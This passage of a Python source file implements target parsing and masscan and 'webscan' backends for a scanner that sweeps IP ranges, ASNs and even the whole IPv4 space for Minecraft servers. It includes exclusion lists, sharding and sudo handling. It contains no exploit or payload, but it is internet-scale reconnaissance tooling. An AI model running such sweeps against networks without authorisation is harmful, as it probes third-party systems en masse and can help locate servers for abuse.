            add_host(f"{ip_str}:{explicit_port}" if explicit_port else ip_str)
        except Exception:
            continue

    targets = []
    for host in hosts:
        if ":" in host and is_valid_ip_port(host):
            targets.append(host)
        else:
            for port in ports:
                targets.append(f"{host}:{port}")
    return [target for target in dict.fromkeys(targets)
            if not is_ignored(target) and not _target_is_excluded(target)]


# ==================== MASSCAN BACKEND ====================
# Two-phase scan for speed:
#   Phase 1 (masscan): fast SYN scan finds open TCP ports across huge ranges.
#   Phase 2 (Python): Minecraft status handshake (ping_server) only on open ports.
# This avoids a full TCP+handshake per host and is orders of magnitude faster
# than the pure-Python ThreadPool scan for CIDR/ASN sweeps.

def is_masscan_available():
    """True when a masscan binary can be executed."""
    exe = shutil.which("masscan")
    if not exe:
        if MASSCAN_BIN and os.path.isabs(MASSCAN_BIN) and os.path.exists(MASSCAN_BIN):
            exe = MASSCAN_BIN
        else:
            return False
    try:
        proc = subprocess.run(
            [exe, "-V"],
            capture_output=True, text=True, timeout=8
        )
        out = (proc.stdout or "") + (proc.stderr or "")
        return "masscan" in out.lower() or proc.returncode == 0
    except Exception:
        return False


def masscan_status_line():
    exe = shutil.which("masscan")
    if not exe:
        return "masscan: not found (Python fallback)"
    try:
        proc = subprocess.run([exe, "-V"], capture_output=True, text=True, timeout=8)
        out = ((proc.stdout or "") + " " + (proc.stderr or "")).strip().splitlines()
        ver = out[0].strip() if out else "found"
        return f"masscan: {exe} ({ver[:60]})"
    except Exception as exc:
        return f"masscan: {exe} (check failed: {exc})"


def _masscan_count_hosts(spec, cap=MASSCAN_MAX_HOSTS):
    """Estimate host count for a masscan target spec without enumerating.
    cap=None disables the cap."""
    try:
        if "/" in spec:
            net = ipaddress.ip_network(spec, strict=False)
            if net.version != 4:
                return 0
            n = net.num_addresses - 2 if net.num_addresses > 2 else net.num_addresses
            n = max(0, n)
            return n if cap is None else min(n, cap + 1)
        if "-" in spec:
            left, right = spec.split("-", 1)
            start = int(ipaddress.ip_address(left.strip()))
            end = int(ipaddress.ip_address(right.strip()))
            if end < start:
                return 0
            n = end - start + 1
            return n if cap is None else min(n, cap + 1)
        ipaddress.ip_address(spec)
        return 1
    except Exception:
        return 0


_IPV4_RANGE_RE = re.compile(r"(\d{1,3}(?:\.\d{1,3}){3})\s*-\s*(\d{1,3}(?:\.\d{1,3}){3})")

def _split_target_tokens(target_text):
    """Split target text on commas, semicolons, spaces and newlines.

    Spaced IPv4 ranges ('10.0.0.1 - 10.0.0.5') are rejoined first so they
    survive as one token; '#' starts a comment.
    """
    text = _IPV4_RANGE_RE.sub(r"\1-\2", target_text or "")
    tokens = []
    for line in text.splitlines():
        line = line.split("#", 1)[0]
        tokens.extend([p for p in re.split(r"[,;\s]+", line.strip()) if p])
    return tokens


# ==================== EXCLUDE.CONF (do-not-scan ranges) ====================
# Anything listed in exclude.conf is carved out of every search, on every
# backend: searching 1.0.0.0/8 with 1.5.0.0/16 excluded sweeps the /8 minus
# that /16 (works for 0.0.0.0/0 too). Entries may be CIDRs (short form like
# "165.160/16" is accepted), dash ranges ("a-b") or single IPs; '#' starts
# a comment and unparseable prose lines are ignored. The file is re-read
# whenever it changes, so edits apply without restarting.

_EXCLUDE_CACHE = {"key": None, "nets": [], "starts": [], "intervals": [],
                  "entries": 0}


def set_exclude_file(path):
    """Point exclude.conf parsing at another file and clear its cache."""
    global EXCLUDE_FILE, _EXCLUDE_CACHE
    EXCLUDE_FILE = str(path or "exclude.conf")
    _EXCLUDE_CACHE = {"key": None, "nets": [], "starts": [], "intervals": [],
                      "entries": 0}


def _normalize_short_cidr(token):
    """'165.160/16' -> '165.160.0.0/16'. None when not short-CIDR-shaped."""
    try:
        m = re.fullmatch(r"(\d{1,3}(?:\.\d{1,3}){0,2})/(\d{1,2})",
                         (token or "").strip())
        if not m:
            return None
        parts = m.group(1).split(".")
        while len(parts) < 4:
            parts.append("0")
        return str(ipaddress.ip_network(
            f"{'.'.join(parts)}/{m.group(2)}", strict=False))
    except Exception:
        return None


def _parse_exclude_token(token):
    """One exclude.conf token -> list[IPv4Network]. Never raises."""
    try:
        t = (token or "").strip()
        if not t:
            return []
        if "/" in t:
            try:
                net = ipaddress.ip_network(t, strict=False)
            except ValueError:
                norm = _normalize_short_cidr(t)
                if not norm:
                    return []
                try:
                    net = ipaddress.ip_network(norm, strict=False)
                except ValueError:
                    return []
            return [net] if net.version == 4 else []
        if "-" in t:
            left, right = t.split("-", 1)
            try:
                start = ipaddress.ip_address(left.strip())
                end = ipaddress.ip_address(right.strip())
            except ValueError:
                return []
            if start.version != 4 or end.version != 4 or int(end) < int(start):
                return []
            return list(ipaddress.summarize_address_range(start, end))
        try:
            addr = ipaddress.ip_address(t)
        except ValueError:
            return []
        if addr.version != 4:
            return []
        return [ipaddress.ip_network(f"{addr}/32")]
    except Exception:
        return []


def _load_exclude_state():
    """Parse exclude.conf (cached by mtime+size). Never raises."""
    global _EXCLUDE_CACHE
    try:
        st = os.stat(EXCLUDE_FILE)
        key = (st.st_mtime, st.st_size)
    except OSError:
        key = None
    if key is not None and _EXCLUDE_CACHE.get("key") == key:
        return _EXCLUDE_CACHE
    nets, entries = [], 0
    if key is not None:
        try:
            with open(EXCLUDE_FILE, "r", encoding="utf-8",
                      errors="replace") as f:
                raw = f.read()
            for token in _split_target_tokens(raw):
                parsed = _parse_exclude_token(token)
                if parsed:
                    entries += 1
                    nets.extend(parsed)
        except Exception:
            nets, entries = [], 0
    try:
        collapsed = list(ipaddress.collapse_addresses(nets)) if nets else []
    except Exception:
        collapsed = list(nets)
    intervals, starts = [], []
    try:
        for net in collapsed:
            s, e = int(net.network_address), int(net.broadcast_address)
            if intervals and s <= intervals[-1][1] + 1:
                intervals[-1][1] = max(intervals[-1][1], e)
            else:
                intervals.append([s, e])
        intervals = [(s, e) for s, e in intervals]
        starts = [s for s, _ in intervals]
    except Exception:
        intervals, starts = [], []
    _EXCLUDE_CACHE = {"key": key, "nets": collapsed, "starts": starts,
                      "intervals": intervals, "entries": entries}
    return _EXCLUDE_CACHE


# Bogons: IPv4 space that is never publicly routable (loopback, RFC1918
# private use, link-local, TEST-NET documentation, benchmarking, multicast,
# reserved). Never stored in the history DB (local test servers are
# meaningless to anyone else, and the DB syncs to the shared network DB).
_BOGON_NETS = tuple(
    ipaddress.ip_network(c) for c in (
        "0.0.0.0/8", "10.0.0.0/8", "127.0.0.0/8", "169.254.0.0/16",
        "172.16.0.0/12", "192.0.0.0/24", "192.0.2.0/24", "192.88.99.0/24",
        "192.168.0.0/16", "198.18.0.0/15", "198.51.100.0/24",
        "203.0.113.0/24", "224.0.0.0/4", "240.0.0.0/4",
        "255.255.255.255/32",
    )
)


def _bogon_containing(ip_int):
    """The bogon net containing this address int, or None. Never raises."""
    try:
        for net in _BOGON_NETS:
            if int(net.network_address) <= ip_int <= int(
                    net.broadcast_address):
                return net
    except Exception:
        pass
    return None


def _is_bogon_ip(ip_str):
    """True when the string is an IPv4 address in bogon space. Never raises.

    Tolerates 'ip:port' (only the host part is tested).
    """
    try:
        t = str(ip_str).strip()
        if t.count(":") == 1 and "." in t:
            t = t.rsplit(":", 1)[0]
        addr = ipaddress.ip_address(t)
        return (addr.version == 4
                and _bogon_containing(int(addr)) is not None)
    except Exception:
        return False


def is_excluded_ip(ip_str):
    """True when the IPv4 address falls inside exclude.conf. Never raises."""
    try:
        addr = ipaddress.ip_address(str(ip_str).strip())
        if addr.version != 4:
            return False
        n = int(addr)
    except Exception:
        return False
    try:
        state = _load_exclude_state()
        intervals, starts = state["intervals"], state["starts"]
    except Exception:
        return False
    try:
        i = bisect.bisect_right(starts, n) - 1
        return i >= 0 and n <= intervals[i][1]
    except Exception:
        return False


def _target_is_excluded(target):
    """'ip' or 'ip:port' covered by exclude.conf. Never raises."""
    try:
        t = (target or "").strip()
        if not t:
            return False
        host = t.rsplit(":", 1)[0] if (t.count(":") == 1 and "." in t) else t
        return is_excluded_ip(host)
    except Exception:
        return False


def _spec_int_range(spec):
    """'IP'/'CIDR'/'start-end' -> (start_int, end_int), IPv4 only, else None."""
    try:
        s = (spec or "").strip()
        if "/" in s:
            net = ipaddress.ip_network(s, strict=False)
            if net.version != 4:
                return None
            return (int(net.network_address), int(net.broadcast_address))
        if "-" in s:
            left, right = s.split("-", 1)
            start = ipaddress.ip_address(left.strip())
            end = ipaddress.ip_address(right.strip())
            if (start.version != 4 or end.version != 4
                    or int(end) < int(start)):
                return None
            return (int(start), int(end))
        addr = ipaddress.ip_address(s)
        if addr.version != 4:
            return None
        return (int(addr), int(addr))
    except Exception:
        return None


def subtract_excludes_from_spec(spec):
    """Range spec minus exclude.conf -> minimal list of CIDR/IP strings.

    '1.0.0.0/8' with '1.5.0.0/16' excluded returns the /8 carved into CIDRs
    that skip the /16; a fully excluded spec returns []. A lone IP keeps its
    plain form. Returns [spec] unchanged when nothing is excluded or the
    spec is unparseable. Never raises.
    """
    try:
        spec = (spec or "").strip()
        if not spec:
            return []
        rng = _spec_int_range(spec)
        if rng is None:
            return []
        lo, hi = rng
        intervals = _load_exclude_state()["intervals"]
        if not intervals:
            return [spec]
        if lo == hi:
            return [] if is_excluded_ip(spec) else [spec]
        gaps, cur = [], lo
        for (es, ee) in intervals:
            if ee < cur:
                continue
            if es > hi:
                break
            if es > cur:
                gaps.append((cur, min(es - 1, hi)))
            cur = ee + 1
            if cur > hi:
                break
        if cur <= hi:
            gaps.append((cur, hi))
        out = []
        for (a, b) in gaps:
            try:
                out.extend(str(n) for n in ipaddress.summarize_address_range(
                    ipaddress.ip_address(a), ipaddress.ip_address(b)))
            except Exception:
                continue
        return out
    except Exception:
        return []


def _next_allowed_host(cur, hi):
    """First int in [cur, hi] not covered by exclude.conf, or None."""
    try:
        state = _load_exclude_state()
        intervals, starts = state["intervals"], state["starts"]
    except Exception:
        return cur if cur <= hi else None
    try:
        while cur <= hi:
            i = bisect.bisect_right(starts, cur) - 1
            if i >= 0 and cur <= intervals[i][1]:
                cur = intervals[i][1] + 1
                continue
            return cur
        return None
    except Exception:
        return cur if cur <= hi else None


def exclude_summary():
    """'' or ' (exclude.conf: N entries)' for status lines. Never raises."""
    try:
        n = int(_load_exclude_state().get("entries", 0) or 0)
    except Exception:
        n = 0
    return f" (exclude.conf: {n} entr{'y' if n == 1 else 'ies'})" if n else ""


def _write_masscan_exclude_file():
    """Normalized exclude.conf -> temp file for masscan --excludefile.

    masscan refuses huge sweeps ("range too big, need confirmation") unless
    at least one --exclude is given, so every masscan run gets this file
    when exclusions exist. As a bonus, masscan itself then skips excluded
    hosts even if our own range carving ever missed one. Returns the temp
    path, or None when there is nothing to exclude. The caller must unlink
    the file once masscan no longer needs it. Never raises.
    """
    try:
        nets = _load_exclude_state().get("nets") or []
        lines = []
        for net in nets:
            try:
                if net.version != 4:
                    continue
                if net.prefixlen == 32:
                    lines.append(str(net.network_address))
                else:
                    lines.append(str(net))
            except Exception:
                continue
        if not lines:
            # masscan refuses internet-scale ranges such as 0.0.0.0/0
            # ("range too big, need confirmation") unless at least one
            # --exclude is supplied.  Exclude an unroutable address so slash0
            # still runs on nodes without an exclude.conf.
            lines = ["0.0.0.0/32"]
        fd, path = tempfile.mkstemp(prefix="mcscan_exclude_", suffix=".conf")
        try:
            with os.fdopen(fd, "w", encoding="utf-8") as f:
                for line in lines:
                    f.write(line + "\n")
        except Exception:
            try:
                os.unlink(path)
            except Exception:
                pass
            return None
        return path
    except Exception:
        return None


def _remove_masscan_exclude_file(path):
    """Best-effort unlink of _write_masscan_exclude_file's temp file."""
    try:
        if path:
            os.unlink(path)
    except Exception:
        pass


def _format_port_spec(ports):
    """Compact sorted port list into masscan ranges (1024-65535, 80,443)."""
    values = []
    for value in ports or []:
        try:
            port = int(value)
        except Exception:
            continue
        if 1 <= port <= 65535:
            values.append(port)
    if not values:
        return "25565"
    values = sorted(set(values))
    parts = []
    start = prev = values[0]
    for port in values[1:]:
        if port == prev + 1:
            prev = port
            continue
        parts.append(str(start) if start == prev else f"{start}-{prev}")
        start = prev = port
    parts.append(str(start) if start == prev else f"{start}-{prev}")
    return ",".join(parts)


def _write_masscan_targets_file(targets):
    """Write targets to a temp file for masscan -iL (avoids argv limits)."""
    try:
        fd, path = tempfile.mkstemp(prefix="mcscan_targets_", suffix=".txt")
        with os.fdopen(fd, "w", encoding="utf-8") as f:
            for target in targets or []:
                target = str(target or "").strip()
                if target:
                    f.write(target + "\n")
        return path
    except Exception:
        return None


def _remove_masscan_targets_file(path):
    try:
        if path:
            os.unlink(path)
    except Exception:
        pass


DEFAULT_SHARD_SEED = 0xC0FFEE


def _masscan_shard_args(shard, seed=None):
    """--shard i/n (+ a shared --seed) so several machines split the space.

    masscan shuffles the target space from a seed; shards are only disjoint
    when every machine uses the SAME seed (masscan itself hints this), so
    sharding defaults to a fixed seed. Returns [] when sharding is off.
    """
    if not shard:
        return []
    try:
        index, total = int(shard[0]), int(shard[1])
    except Exception:
        return []
    if not (1 <= index <= total <= 1_000_000):
        return []
    try:
        seed_value = DEFAULT_SHARD_SEED if seed is None else int(seed)
    except Exception:
        seed_value = DEFAULT_SHARD_SEED
    return ["--shard", f"{index}/{total}", "--seed", str(seed_value)]


def _masscan_estimate_probes(masscan_targets, ports):
    """Total SYN probes masscan will send (hosts x ports), arithmetic only."""
    try:
        nports = len(ports or [25565]) or 1
    except Exception:
        nports = 1
    total = 0
    for spec in masscan_targets or []:
        total += _masscan_count_hosts(spec, cap=None)
    return total * max(1, nports)


def _masscan_estimate_seconds(masscan_targets, ports, rate, wait):
    """Expected sweep duration in seconds (probes/rate + post-scan wait)."""
    try:
        rate = max(1, int(rate))
    except Exception:
        rate = MASSCAN_DEFAULT_RATE
    try:
        wait = max(0, int(wait))
    except Exception:
        wait = MASSCAN_DEFAULT_WAIT
    return _masscan_estimate_probes(masscan_targets, ports) / rate + wait


def _masscan_default_timeout(masscan_targets, ports, rate, wait):
    """Watchdog timeout scaled to the sweep size: expected + wait + margin.

    A fixed timeout killed big sweeps early: a /8 at 10kpps needs ~28min,
    so the old fixed 330s always 'ended' the scan around 20%.
    """
    try:
        expected = _masscan_estimate_seconds(masscan_targets, ports, rate, wait)
    except Exception:
        expected = 0
    return max(120, int(expected + MASSCAN_OUTPUT_TIMEOUT_MARGIN + 60))


def _format_masscan_eta(seconds):
    try:
        seconds = max(0, int(seconds))
    except Exception:
        return ""
    if seconds < 10:
        return ""
    if seconds < 120:
        return f" (~{seconds}s)"
    mins = seconds / 60
    if mins < 90:
        return f" (~{mins:.0f} min)"
    return f" (~{mins / 60:.1f} h)"


def _masscan_note_is_partial(note):
    low = (note or "").lower()
    return "timed out" in low or "partial" in low


def build_masscan_inputs(target_text, ports):
    """Convert GUI target text into masscan ranges + direct ip:port targets.

    Accepts any mix of IPs, CIDRs, start-end ranges, ASNs and hostnames,
    separated by commas, spaces, semicolons or newlines.

    Returns (masscan_targets, direct_targets):
      masscan_targets: list of 'IP', 'CIDR' or 'start-end' strings for masscan.
      direct_targets: list of 'ip:port' strings to ping directly (explicit ports
        outside the scan port list, or entries masscan cannot express).
    Hostnames are resolved to IPs for masscan; unresolvable names are skipped.

    Every valid range is passed through: masscan sweeps huge/multi ranges
    natively (timeout and progress scale with the size), so unlike the
    Python path there is no host budget that could silently drop a range.
    """
    ports = list(dict.fromkeys(int(p) for p in (ports or [25565]) if 1 <= int(p) <= 65535)) or [25565]
    port_set = set(ports)
    masscan_targets = []
    direct_targets = []
    seen_range = set()

    def add_range(spec):
        spec = spec.strip()
        if not spec or spec in seen_range:
            return
        try:
            subs = subtract_excludes_from_spec(spec)
        except Exception:
            subs = [spec]
        for sub in subs:
            sub = (sub or "").strip()
            if not sub or sub in seen_range:
                continue
            if _masscan_count_hosts(sub, cap=None) <= 0:
                continue
            seen_range.add(sub)
            masscan_targets.append(sub)

    def add_direct(ip_port):
        if (ip_port not in direct_targets and not is_ignored(ip_port)
                and not _target_is_excluded(ip_port)):
            direct_targets.append(ip_port)

    tokens = _split_target_tokens(target_text)

    for token in tokens:
        try:
            if re.match(r"^(?:AS)?\d+$", token, re.I):
                try:
                    prefixes = fetch_asn_prefixes(token)
                except Exception:
                    continue
                for prefix in prefixes:
                    try:
                        net = ipaddress.ip_network(prefix, strict=False)
                    except ValueError:
                        continue
                    if net.version != 4:
                        continue
                    add_range(str(net))
                continue
            if "/" in token:
                host_part = token.split("/")[0]
                if ":" in host_part and not host_part.replace(".", "").replace(":", "").strip().isdigit():
                    pass
                try:
                    net = ipaddress.ip_network(token, strict=False)
                except ValueError:
                    continue
                if net.version != 4:
                    continue
                add_range(str(net))
                continue
            if "-" in token and "/" not in token and ":" not in token:
                left, right = token.split("-", 1)
                try:
                    start = ipaddress.ip_address(left.strip())
                    end = ipaddress.ip_address(right.strip())
                except ValueError:
                    continue
                if start.version != 4 or end.version != 4 or int(end) < int(start):
                    continue
                add_range(f"{start}-{end}")
                continue
            if ":" in token:
                host, port_txt = token.rsplit(":", 1)
                host = host.strip()
                try:
                    explicit_port = int(port_txt.strip())
                except ValueError:
                    continue
                if not (1 <= explicit_port <= 65535):
                    continue
                try:
                    ipaddress.ip_address(host)
                    ip_str = host
                except ValueError:
                    try:
                        ip_str = socket.gethostbyname(host)
                    except Exception:
                        continue
                if explicit_port in port_set:
                    add_range(ip_str)
                else:
                    add_direct(f"{ip_str}:{explicit_port}")
                continue
            try:
                ipaddress.ip_address(token)
                add_range(token)
                continue
            except ValueError:
                pass
            try:
                ip_str = socket.gethostbyname(token)
            except Exception:
                continue
            add_range(ip_str)
        except Exception:
            continue

    return masscan_targets, [t for t in dict.fromkeys(direct_targets) if not is_ignored(t)]


def parse_masscan_json_file(path):
    """Parse masscan -oJ output file into ['ip:port', ...]."""
    try:
        with open(path, "r", encoding="utf-8") as f:
            raw = f.read()
    except FileNotFoundError:
        return []
    return parse_masscan_json_text(raw)


def parse_masscan_json_text(raw):
    """Parse masscan -oJ output text into ['ip:port', ...]."""
    raw = (raw or "").strip()
    if not raw:
        return []
    found = []
    try:
        data = json.loads(raw)
    except Exception:
        data = None
    if isinstance(data, list):
        for entry in data:
            if not isinstance(entry, dict):
                continue
            ip = entry.get("ip")
            for p in entry.get("ports") or []:
                try:
                    port = int((p or {}).get("port", 0))
                    status = str((p or {}).get("status", "open")).lower()
                except Exception:
                    continue
                if ip and 1 <= port <= 65535 and status == "open":
                    found.append(f"{ip}:{port}")
    elif isinstance(data, dict):
        ip = data.get("ip")
        for p in data.get("ports") or []:
            try:
                port = int((p or {}).get("port", 0))
            except Exception:
                continue
            if ip and 1 <= port <= 65535:
                found.append(f"{ip}:{port}")
    else:
        for line in raw.splitlines():
            line = line.strip().rstrip(",")
            if not line or line in ("[", "]"):
                continue
            try:
                entry = json.loads(line)
            except Exception:
                continue
            ip = entry.get("ip")
            for p in entry.get("ports") or []:
                try:
                    port = int((p or {}).get("port", 0))
                except Exception:
                    continue
                if ip and 1 <= port <= 65535:
                    found.append(f"{ip}:{port}")
    return [t for t in dict.fromkeys(found)
            if not is_ignored(t) and not _target_is_excluded(t)]


_MASSCAN_DISCOVERED_RE = re.compile(r"Discovered\s+open\s+port\s+(\d{1,5})/(\w+)\s+on\s+(\S+)")

def parse_masscan_discovered_line(line):
    """Parse 'Discovered open port 25565/tcp on 1.2.3.4' (masscan --interactive)."""
    m = _MASSCAN_DISCOVERED_RE.search(line or "")
    if not m:
        return None
    try:
        port = int(m.group(1))
    except ValueError:
        return None
    host = m.group(3)
    if not host or not (1 <= port <= 65535):
        return None
    return f"{host}:{port}"


def _masscan_failure_markers(output):
    low = (output or "").lower()
    return ("sorry, try again" in low or "incorrect password" in low
            or "no tty present" in low or "sudo: " in low
            or "could not open file" in low
            or "permission denied" in low or "need to sudo" in low
            or "run as root" in low or "fail: " in low)


def _raise_masscan_error(returncode, output):
    """Raise the most helpful exception for a failed masscan run."""
    output = (output or "").strip()
    low = output.lower()
    if ("sorry, try again" in low or "incorrect password" in low
            or "no tty present" in low or "sudo: " in low):
        raise PermissionError(
            "sudo authentication failed (wrong password or not allowed "
            "to run masscan with sudo). " + output[:300]
        )
    if "could not open file" in low:
        raise RuntimeError(
            "masscan could not open its output destination. " + output[:300]
        )
    if "permission denied" in low or "need to sudo" in low or "run as root" in low:
        raise PermissionError(
            "masscan needs raw-socket privileges. Run as root/Administrator "
            "(Linux: sudo, Windows: admin + Npcap) or use Python backend. "
            + output[:300]
        )
    raise RuntimeError(f"masscan failed (exit {returncode}): {output[:500]}")


def _masscan_popen(cmd, sudo_password, merge_stderr=False, binary_stream=False):
    """Start masscan; feed a sudo password via stdin when given, then close it
    at once so sudo can never block on a tty prompt. With merge_stderr=True,
    stderr is folded into stdout (one pipe to drain, no deadlock possible).
    With binary_stream=True the stdout pipe is binary (for manual chunk reads)."""
    proc = subprocess.Popen(
        cmd,
        stdin=subprocess.PIPE if sudo_password is not None else subprocess.DEVNULL,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT if merge_stderr else subprocess.PIPE,
        text=not binary_stream, bufsize=1 if not binary_stream else -1,
    )
    if sudo_password is not None:
        try:
            if binary_stream:
                proc.stdin.write((sudo_password + "\n").encode("utf-8", "replace"))
            else:
                proc.stdin.write(sudo_password + "\n")
        except Exception:
            pass
        try:
            proc.stdin.close()
        except Exception:
            pass
    return proc


_MASSCAN_PROGRESS_RE = re.compile(r"rate:\s*([\d.]+)-kpps,\s*([\d.]+)%\s*done")

def parse_masscan_progress(fragment):
    """Parse masscan's status line ('rate: 9.83-kpps, 12.34% done, ...').
    Returns (percent_float, rate_kpps_str) or None."""
    m = _MASSCAN_PROGRESS_RE.search(fragment or "")
    if not m:
        return None
    try:
        return float(m.group(2)), m.group(1)
    except ValueError:
        return None


def format_stream_status(opened, probed, found, pct=None, rate=None, total=None):
    """Status-bar text for a live masscan sweep."""
    if pct is None:
        text = f"masscan: {opened} open | handshake: {probed} | Minecraft: {found}"
    elif rate:
        text = (f"masscan: {pct:.0f}% @ {rate}kpps | {opened} open | "
                f"handshake: {probed} | Minecraft: {found}")
    else:
        text = f"masscan: {pct:.0f}% | {opened} open | handshake: {probed} | Minecraft: {found}"
    try:
        if total and int(total) > 0:
            text += f" | ~{int(total):,} hosts"
    except Exception:
        pass
    return text


class ScanStopped(Exception):
    """Raised when the user cancels a running scan (Stop button / new scan)."""


# ==================== MINESCAN BACKEND ====================
# Unprivileged alternative to masscan: the companion Rust `webscan` scanner
# (`cargo build --release`) does unprivileged async TCP + Minecraft Server
# List Ping and streams NDJSON hits on stdout plus an
# "Attempts: … | TCP Open: … | Minecraft: …" progress line on stderr.
# No root, no sudo, no raw sockets — unlike masscan.
#
# Like the masscan path, each hit is handed to the table/DB the moment it
# arrives; webscan already did the Minecraft handshake, so no second pool
# is needed.

MINESCAN_CONCURRENCY = 500  # webscan default (threads)
MINESCAN_RETRIES = 1  # webscan default
# Default minescan handshake rate (full TCP+Minecraft handshakes/sec from
# this host). Deliberately gentle: burst rates trip target-side flood
# protection and servers get MISSED (a /24 at 10k/s = 254 SYNs in ~25ms,
# then a minutes-long block). The masscan "Rate (pps)" box counts cheap SYN
# packets, not full handshakes, so its default must never apply here.
MINESCAN_DEFAULT_RATE = 200
MINESCAN_CONNECT_TIMEOUT = 3
MINESCAN_MINECRAFT_TIMEOUT = 5
MINESCAN_MAX_HOSTS = 1000000  # cap for *expanded* targets only (native ranges stream)
MINESCAN_OUTPUT_TIMEOUT_MARGIN = 30

_MS_STATS_RE = {
    "attempts": re.compile(r"Attempts:\s*([0-9]+)"),
    "tcp_open": re.compile(r"TCP Open:\s*([0-9]+)"),
    "minecraft": re.compile(r"Minecraft:\s*([0-9]+)"),
    "rate": re.compile(r"Rate:\s*([0-9.]+)/s"),
    "elapsed": re.compile(r"Elapsed:\s*([0-9]+)s"),
}


def locate_minescan_binary(override=""):
    """Find the webscan binary: explicit path, $WEBSCAN_BIN/$MINESCAN_BIN,
    known build locations, then PATH. Returns "" when not found."""
    o = (override or "").strip()
    if o:
        return o if (os.path.isfile(o) and os.access(o, os.X_OK)) else ""
    for env in ("WEBSCAN_BIN", "MINESCAN_BIN"):
        v = (os.environ.get(env) or "").strip()
        if v and os.path.isfile(v) and os.access(v, os.X_OK):
            return v
    try:
        here = os.path.dirname(os.path.abspath(__file__))
    except Exception:
        here = ""
    candidates = []
    if here:
        # Beside the script itself: just drop the webscan binary next to
        # scanner.py and it is picked up with zero configuration.
        candidates.append(os.path.join(here, "webscan"))
    candidates += [
        os.path.abspath(os.path.join("minescan", "target", "release", "webscan")),
        os.path.abspath("webscan"),
    ]
    for cand in candidates:
        try:
            if os.path.isfile(cand) and os.access(cand, os.X_OK):
                return cand
        except Exception:
            continue
    for name in ("webscan", "minescan"):
        found = shutil.which(name)
        if found:
            return found
    return ""


def is_minescan_available(override=""):
    """True when the webscan binary exists and looks right (--help probe)."""
    exe = locate_minescan_binary(override)
    if not exe:
        return False
    try:
        proc = subprocess.run([exe, "--help"], capture_output=True,
                              text=True, timeout=10)
        out = ((proc.stdout or "") + " " + (proc.stderr or "")).lower()
        return "minecraft" in out or "--ports" in out
    except Exception:
        return False


def minescan_status_line(override=""):
    exe = locate_minescan_binary(override)
    if not exe:
        return ("minescan: webscan binary not found (build it with "
                "`cargo build --release` from the webscan source, or set WEBSCAN_BIN)")
    if not is_minescan_available(override):
        return f"minescan: {exe} (--help check failed)"
    return f"minescan: {exe} (unprivileged async, no sudo needed)"


def parse_minescan_hit(line):
    """Parse one webscan NDJSON hit into a ping_server-style result dict.

    Returns None for blank lines, {"protocol": "tcp"} open-port lines and
    garbage. Shape matches ping_server() output so table/DB/whitelist code
    works unchanged (no player sample: cracked stays undiscovered here).
    """
    try:
        data = json.loads((line or "").strip())
    except Exception:
        return None
    if not isinstance(data, dict):
        return None
    proto = str(data.get("protocol", "") or "").lower()
    if proto and proto != "minecraft":
        return None
    ip = str(data.get("ip", "") or "").strip()
    try:
        port = int(data.get("port", 0))
    except Exception:
        return None
    if not ip or not (1 <= port <= 65535):
        return None
    try:
        ipaddress.ip_address(ip)
    except ValueError:
        return None
    version = str(data.get("version", "") or "").strip() or "N/A"
    try:
        online = max(0, int(data.get("players_online", 0) or 0))
    except Exception:
        online = 0
    try:
        maximum = max(0, int(data.get("players_max", 0) or 0))
    except Exception:
        maximum = 0
    protocol = sanitize_protocol(data.get("protocol_version"))
    motd = sanitize_motd(data.get("description", "") or "")
    return {"ip": f"{ip}:{port}", "motd": motd, "players": online,
            "max_players": maximum, "version": version, "protocol": protocol,
            "cracked": False, "players_sample": []}


def parse_minescan_stats(segment):
    """Parse a webscan stderr progress segment.

    ("Attempts: 123 | TCP Open: 45 | Minecraft: 6 | … Rate: 8200/s |
    Elapsed: 12s") -> dict, or None when it carries no counters.
    """
    seg = segment or ""
    try:
        m = _MS_STATS_RE["attempts"].search(seg)
        if not m:
            return None
        out = {"attempts": int(m.group(1)), "tcp_open": 0, "minecraft": 0,
               "rate": 0.0, "elapsed": 0}
        for key in ("tcp_open", "minecraft", "elapsed"):
            mm = _MS_STATS_RE[key].search(seg)
            if mm:
                try:
                    out[key] = int(mm.group(1))
                except Exception:
                    pass
        mm = _MS_STATS_RE["rate"].search(seg)
        if mm:
            try:
                out["rate"] = float(mm.group(1))
            except Exception:
                pass
        return out
    except Exception:
        return None


def build_minescan_inputs(target_text, ports, max_hosts=MINESCAN_MAX_HOSTS):
    """Convert GUI target text into webscan runs.

    IPs/CIDRs/ASN prefixes stream natively (never expanded, never capped);
    dash ranges, hostnames and ip:port entries expand to IPs (bounded by
    max_hosts) and ride along grouped by port. Returns
    (runs, warnings) where each run is {"targets": [...], "ports": [...],
    "estimate": hosts*ports}.
    """
    ports = list(dict.fromkeys(int(p) for p in (ports or [25565]) if 1 <= int(p) <= 65535)) or [25565]
    port_set = set(ports)
    ranges = []
    seen_range = set()
    main_ips = []
    seen_main = set()
    foreign = {}  # off-list port -> [ips]
    expanded_total = 0
    warnings = []
    excluded_hosts = 0

    def add_range(spec):
        nonlocal excluded_hosts
        if spec and spec not in seen_range:
            try:
                before = _masscan_count_hosts(spec, cap=None)
                subs = subtract_excludes_from_spec(spec)
                after = sum(_masscan_count_hosts(s, cap=None) for s in subs)
                if after < before:
                    excluded_hosts += before - after
            except Exception:
                subs = [spec]
            for sub in subs:
                if sub not in seen_range:
                    seen_range.add(sub)
                    ranges.append(sub)

    for token in _split_target_tokens(target_text):
        try:
            if re.match(r"^(?:AS)?\d+$", token, re.I):
                try:
                    prefixes = fetch_asn_prefixes(token)
                except Exception as exc:
                    warnings.append(f"ASN {token}: {exc}")
                    continue
                n = 0
                for prefix in prefixes:
                    try:
                        net = ipaddress.ip_network(prefix, strict=False)
                    except ValueError:
                        continue
                    if net.version != 4:
                        continue
                    before_ranges = len(ranges)
                    add_range(str(net))
                    if len(ranges) > before_ranges:
                        n += 1
                warnings.append(f"ASN {token}: {n} prefix(es) stream to minescan")
                continue
            if "/" in token:
                try:
                    net = ipaddress.ip_network(token, strict=False)
                except ValueError:
                    continue
                if net.version != 4:
                    continue
                add_range(str(net))
                continue
            if "-" in token and "/" not in token and ":" not in token:
                left, right = token.split("-", 1)
                try:
                    start = ipaddress.ip_address(left.strip())
                    end = ipaddress.ip_address(right.strip())
                except ValueError:
                    continue
                if start.version != 4 or end.version != 4 or int(end) < int(start):
                    continue
                remaining = max(0, max_hosts - expanded_total)
                for ip in expand_ip_range(left, right, remaining):
                    if expanded_total >= max_hosts:
                        warnings.append("host limit reached; remaining targets skipped")
                        break
                    if is_excluded_ip(ip):
                        excluded_hosts += 1
                        continue
                    if ip not in seen_main:
                        seen_main.add(ip)
                        main_ips.append(ip)
                        expanded_total += 1
                continue
            host, explicit_port = None, None
